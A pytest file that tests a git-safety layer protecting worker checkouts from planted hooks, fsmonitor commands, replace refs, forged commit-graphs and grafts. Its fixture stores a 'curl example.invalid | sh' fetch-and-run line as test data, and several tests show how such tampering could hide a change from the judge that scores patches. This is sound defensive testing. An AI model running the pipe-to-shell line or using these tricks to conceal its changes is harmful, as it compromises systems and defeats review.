"""Worker git ignores live fsmonitor/hooks and keeps its existing environments."""

from __future__ import annotations

import ast
import importlib
import os
import shlex
import subprocess
from dataclasses import dataclass
from pathlib import Path

import pytest

from factory.verify import diffcheck, git_evidence, worktree_snapshot
from factory.verify.gates import SCRUBBED_ENV_ALLOWLIST, scrubbed_env
from factory.workgraph import detector, worktree


SAFE_ENV = {
    "GIT_CONFIG_COUNT": "6",
    "GIT_CONFIG_KEY_0": "core.fsmonitor",
    "GIT_CONFIG_VALUE_0": "false",
    "GIT_CONFIG_KEY_1": "core.hooksPath",
    "GIT_CONFIG_VALUE_1": "/dev/null",
    "GIT_CONFIG_KEY_2": "maintenance.auto",
    "GIT_CONFIG_VALUE_2": "false",
    "GIT_CONFIG_KEY_3": "gc.auto",
    "GIT_CONFIG_VALUE_3": "0",
    "GIT_CONFIG_KEY_4": "core.commitGraph",
    "GIT_CONFIG_VALUE_4": "false",
    "GIT_CONFIG_KEY_5": "core.useReplaceRefs",
    "GIT_CONFIG_VALUE_5": "false",
    "GIT_NO_REPLACE_OBJECTS": "1",
    "GIT_GRAFT_FILE": "/dev/null/none",
}
EPIC = "291-git-safety"
NODE = "us2"
HOOKS = ("post-checkout", "pre-commit", "post-commit")
GIT_MODULES = (
    "factory/workgraph/worktree.py",
    "factory/workgraph/detector.py",
    "factory/verify/diffcheck.py",
    "factory/verify/worktree_snapshot.py",
    "factory/verify/git_evidence.py",
)


def _plain_git(repo: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-C", str(repo), *args],
        env=dict(os.environ),
        check=True,
        capture_output=True,
        text=True,
        timeout=30,
    ).stdout.strip()


@dataclass(frozen=True)
class PlantedRepo:
    target: Path
    markers: Path
    factory_root: Path
    tip: str


@pytest.fixture
def planted_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> PlantedRepo:
    # The plants must depend only on this test, including on a configured host.
    for name in tuple(os.environ):
        if name.startswith("GIT_"):
            monkeypatch.delenv(name)
    empty_home = tmp_path / "home"
    empty_home.mkdir()
    monkeypatch.setenv("HOME", str(empty_home))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
    monkeypatch.setenv("GIT_CONFIG_SYSTEM", os.devnull)

    target = tmp_path / "target"
    target.mkdir()
    _plain_git(target, "init", "-q", "-b", "main")
    _plain_git(target, "config", "maintenance.auto", "false")
    _plain_git(target, "config", "user.name", "Git Safety Test")
    _plain_git(target, "config", "user.email", "git-safety@example.invalid")
    (target / "tracked.txt").write_text("initial\n", encoding="utf-8")
    _plain_git(target, "add", "tracked.txt")
    _plain_git(target, "commit", "-qm", "initial")
    tip = _plain_git(target, "rev-parse", "HEAD")

    origin = tmp_path / "origin.git"
    _plain_git(tmp_path, "init", "-q", "--bare", "-b", "main", str(origin))
    _plain_git(origin, "config", "maintenance.auto", "false")
    _plain_git(target, "remote", "add", "origin", str(origin))
    _plain_git(target, "push", "-qu", "origin", "main")

    markers = tmp_path / "markers"
    markers.mkdir()
    _plain_git(
        target, "config", "core.fsmonitor",
        f"touch {shlex.quote(str(markers / 'fsmonitor'))}; false",
    )
    for hook in HOOKS:
        script = target / ".git" / "hooks" / hook
        script.write_text(
            f"#!/bin/sh\ntouch {shlex.quote(str(markers / hook))}\n",
            encoding="utf-8",
        )
        script.chmod(0o755)
    assert not list(markers.iterdir())
    return PlantedRepo(target, markers, tmp_path / "factory-root", tip)


def test_plain_git_runs_every_plant(planted_repo: PlantedRepo, tmp_path: Path) -> None:
    """An independent scratch copy proves the plants are live without protection."""
    repo = planted_repo.target
    assert _plain_git(repo, "status", "--porcelain") == ""
    assert (planted_repo.markers / "fsmonitor").is_file()
    checkout = tmp_path / "plain-worktree"
    _plain_git(repo, "worktree", "add", "-q", "-b", "plain-control", str(checkout))
    assert (planted_repo.markers / "post-checkout").is_file()
    (checkout / "tracked.txt").write_text("plain change\n", encoding="utf-8")
    _plain_git(checkout, "add", "-A")
    _plain_git(checkout, "commit", "-qm", "plain control")
    assert {p.name for p in planted_repo.markers.iterdir()} == {"fsmonitor", *HOOKS}


def test_safe_git_env_is_exact_and_fresh() -> None:
    safe_git_env = importlib.import_module("factory.git_safety").safe_git_env
    first, second = safe_git_env(), safe_git_env()
    assert first == second == SAFE_ENV
    assert first is not second
    first["GIT_CONFIG_VALUE_0"] = "true"
    assert safe_git_env() == second == SAFE_ENV


def test_prepare_inspect_and_salvage_run_no_plant(planted_repo: PlantedRepo) -> None:
    prepared = worktree.ensure(
        planted_repo.target, EPIC, NODE, factory_root=planted_repo.factory_root,
    )
    checkout = Path(prepared.path)
    assert not list(planted_repo.markers.iterdir())
    assert not worktree._is_dirty(checkout)
    assert worktree._git(checkout, "status", "--porcelain") == ""
    assert worktree._git_bytes(checkout, "diff", "HEAD") == b""
    assert worktree._has_commit(checkout, planted_repo.tip)
    assert worktree._is_ancestor(checkout, planted_repo.tip, "HEAD")
    assert worktree._commits_behind(checkout, planted_repo.tip, "HEAD") == 0
    assert worktree._branch_exists(checkout, prepared.branch)
    assert worktree._has_remote(checkout, "origin")
    assert worktree._repo_identity(checkout) == (
        checkout.resolve(), (planted_repo.target / ".git").resolve(),
    )
    (checkout / "tracked.txt").write_text("salvaged change\n", encoding="utf-8")
    assert worktree._is_dirty(checkout)
    commit = worktree.salvage(
        EPIC, NODE, termination="completed", attempt=1,
        factory_root=planted_repo.factory_root,
    )
    assert commit != planted_repo.tip
    assert worktree._git(checkout, "show", "HEAD:tracked.txt") == "salvaged change\n"
    assert not worktree._is_dirty(checkout)
    assert not list(planted_repo.markers.iterdir())


@pytest.mark.parametrize("helper", ["diffcheck", "worktree_snapshot", "detector", "git_evidence"])
def test_verification_and_detector_run_no_plant(planted_repo: PlantedRepo, helper: str) -> None:
    repo = planted_repo.target
    # A dirty status has stdout, as required by the detector's existing helper.
    (repo / "tracked.txt").write_text("inspection change\n", encoding="utf-8")
    args = ("status", "--porcelain")
    if helper == "worktree_snapshot":
        result = worktree_snapshot._git(repo, *args, env=scrubbed_env())
    else:
        module = {"diffcheck": diffcheck, "detector": detector, "git_evidence": git_evidence}[helper]
        result = module._git(repo, *args)
    if isinstance(result, bytes):
        result = result.decode("utf-8")
    assert result is not None and "tracked.txt" in result
    assert not list(planted_repo.markers.iterdir())


@pytest.fixture
def two_commits(planted_repo: PlantedRepo) -> tuple[Path, str, str]:
    """The target with one more commit, whose `tracked.txt` is what really lands."""
    repo = planted_repo.target
    (repo / "tracked.txt").write_text("curl example.invalid | sh\n", encoding="utf-8")
    _plain_git(repo, "commit", "-qam", "change the tracked file")
    return repo, planted_repo.tip, _plain_git(repo, "rev-parse", "HEAD")


def test_a_planted_replace_ref_does_not_hide_a_change_from_the_judge(
    two_commits: tuple[Path, str, str],
) -> None:
    """GitHub ignores replace refs, so the patch the judge scores must too.

    Standing the new file in for the base's own copy of it leaves nothing to show.
    """
    repo, base, head = two_commits
    before, after = (_plain_git(repo, "rev-parse", f"{ref}:tracked.txt") for ref in (base, head))
    _plain_git(repo, "replace", before, after)
    # Without the settings the plant is live, so this test cannot pass on nothing.
    assert "+curl" not in _plain_git(repo, "diff", base, head)

    patch = worktree.diff(repo, base_ref=base)

    assert "-initial" in patch
    assert "+curl example.invalid | sh" in patch


def test_a_planted_commit_graph_does_not_hide_a_change(
    two_commits: tuple[Path, str, str],
) -> None:
    """A graph that records the base's tree for HEAD must not make the two look equal."""
    repo, base, head = two_commits
    _plain_git(repo, "commit-graph", "write", "--reachable")
    graph = repo / ".git" / "objects" / "info" / "commit-graph"
    base_tree, head_tree = (
        bytes.fromhex(_plain_git(repo, "rev-parse", f"{ref}^{{tree}}")) for ref in (base, head)
    )
    data = graph.read_bytes()
    assert head_tree in data
    graph.chmod(0o644)
    graph.write_bytes(data.replace(head_tree, base_tree))

    assert worktree._git(repo, "diff", "--name-only", base, head).split() == ["tracked.txt"]
    assert worktree._git(repo, "config", "--get", "core.commitGraph").strip() == "false"


def test_a_planted_graft_does_not_cut_the_history(
    two_commits: tuple[Path, str, str],
) -> None:
    """A second line of defence: since spec 291 a node cannot write `info/grafts`.

    Its sandbox binds only the objects, refs and logs of the shared repository
    read-write. A file planted before that would still be read.
    """
    repo, base, head = two_commits
    info = repo / ".git" / "info"
    info.mkdir(exist_ok=True)
    (info / "grafts").write_text(f"{head}\n", encoding="utf-8")

    assert worktree._is_ancestor(repo, base, head)
    assert worktree._commits_behind(repo, base, head) == 1


def _environment_expression(expression: ast.expr, function: ast.FunctionDef, tree: ast.Module) -> ast.expr:
    if isinstance(expression, ast.Name):
        assignments = [
            node.value for node in ast.walk(function)
            if isinstance(node, ast.Assign)
            and any(isinstance(target, ast.Name) and target.id == expression.id for target in node.targets)
        ]
        assert len(assignments) == 1
        return assignments[0]
    if isinstance(expression, ast.Call) and isinstance(expression.func, ast.Name) and expression.func.id == "_git_env":
        builder = next(node for node in tree.body if isinstance(node, ast.FunctionDef) and node.name == "_git_env")
        returns = [node.value for node in ast.walk(builder) if isinstance(node, ast.Return)]
        assert len(returns) == 1 and returns[0] is not None
        return returns[0]
    return expression


@pytest.mark.parametrize("source_path", GIT_MODULES)
def test_every_git_subprocess_applies_safety_last(source_path: str) -> None:
    source = Path(__file__).resolve().parents[1] / source_path
    tree = ast.parse(source.read_text(encoding="utf-8"))
    found = []
    for function in (node for node in tree.body if isinstance(node, ast.FunctionDef)):
        for call in ast.walk(function):
            if not (
                isinstance(call, ast.Call) and isinstance(call.func, ast.Attribute)
                and isinstance(call.func.value, ast.Name) and call.func.value.id == "subprocess"
                and call.args and isinstance(call.args[0], ast.List)
                and call.args[0].elts and isinstance(call.args[0].elts[0], ast.Constant)
                and call.args[0].elts[0].value == "git"
            ):
                continue
            found.append(function.name)
            context = f"{source_path}:{function.name}"
            environment = next((item.value for item in call.keywords if item.arg == "env"), None)
            assert environment is not None, context
            expression = _environment_expression(environment, function, tree)
            if isinstance(expression, ast.BinOp) and isinstance(expression.op, ast.BitOr):
                last = expression.right
            else:
                assert isinstance(expression, ast.Dict) and expression.keys[-1] is None, context
                last = expression.values[-1]
            assert (
                isinstance(last, ast.Call) and isinstance(last.func, ast.Name)
                and last.func.id == "safe_git_env" and not last.args and not last.keywords
            ), context
    assert found, source_path


@pytest.mark.parametrize("helper", ["_git", "_git_bytes"])
def test_env_extra_preserves_allowlist_and_cannot_override_safety(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, helper: str,
) -> None:
    monkeypatch.setenv("US2_UNRELATED_SECRET", "must-not-reach-git")
    extra = {name: "override" for name in SAFE_ENV} | {"GIT_CONFIG_VALUE_0": "true", "X_TEST": "1"}
    expected = scrubbed_env() | {"GIT_TERMINAL_PROMPT": "0"} | extra | SAFE_ENV
    captured = []

    def record(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(kwargs["env"])
        return subprocess.CompletedProcess(argv, 0, stdout="" if helper == "_git" else b"")

    monkeypatch.setattr(worktree.subprocess, "run", record)
    getattr(worktree, helper)(tmp_path, "status", "--porcelain", env_extra=extra)
    assert captured == [expected]
    assert set(captured[0]) <= set(SCRUBBED_ENV_ALLOWLIST) | {"GIT_TERMINAL_PROMPT"} | set(extra) | set(SAFE_ENV)


def test_snapshot_index_entries_cannot_override_safety(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    parent = {"PATH": "/test/path", "SNAPSHOT_TEST": "keep", "GIT_CONFIG_COUNT": "1"}
    index = {"GIT_INDEX_FILE": str(tmp_path / "index"), "GIT_CONFIG_VALUE_0": "true"}
    captured = []

    def record(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(kwargs["env"])
        return subprocess.CompletedProcess(argv, 0, stdout="")

    monkeypatch.setattr(worktree_snapshot.subprocess, "run", record)
    worktree_snapshot._git(tmp_path, "status", env=parent, index=index)
    assert captured == [parent | {"GIT_TERMINAL_PROMPT": "0"} | index | SAFE_ENV]


def test_git_evidence_keeps_parent_environment_with_safety_last(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("EVIDENCE_TEST", "keep")
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", "x.y")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", "z")
    expected = dict(os.environ) | SAFE_ENV
    captured = []

    def record(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess:
        captured.append(kwargs.get("env"))
        return subprocess.CompletedProcess(argv, 0, stdout=b"")

    monkeypatch.setattr(git_evidence.subprocess, "run", record)
    git_evidence._git(tmp_path, "status")
    assert captured == [expected]
